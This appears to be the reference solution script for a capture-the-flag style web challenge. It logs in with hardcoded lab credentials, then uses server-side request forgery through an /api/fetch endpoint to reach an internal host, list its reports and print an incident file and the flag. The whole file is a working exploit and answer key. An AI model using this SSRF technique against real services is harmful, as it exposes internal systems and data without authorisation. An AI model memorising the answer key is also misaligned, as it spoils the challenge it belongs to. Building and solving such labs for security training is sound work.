"""Reference solve for the private solution package."""

import os

import requests


BASE_URL = os.environ.get("BASE_URL", "http://127.0.0.1:8080").rstrip("/")


def main():
    client = requests.Session()
    login = client.post(
        f"{BASE_URL}/login",
        data={"username": "analyst", "password": "transferbox"},
        timeout=5,
    )
    login.raise_for_status()

    def fetch(path):
        response = client.get(
            f"{BASE_URL}/api/fetch",
            params={"url": f"http://paper-vault:5000{path}"},
            timeout=5,
        )
        response.raise_for_status()
        return response.text

    root = fetch("/")
    assert "/reports/" in root
    records = fetch("/reports/")
    assert "incident.txt" in records
    print(fetch("/reports/incident.txt"), end="")
    print(fetch("/reports/flag.txt"), end="")


if __name__ == "__main__":
    main()
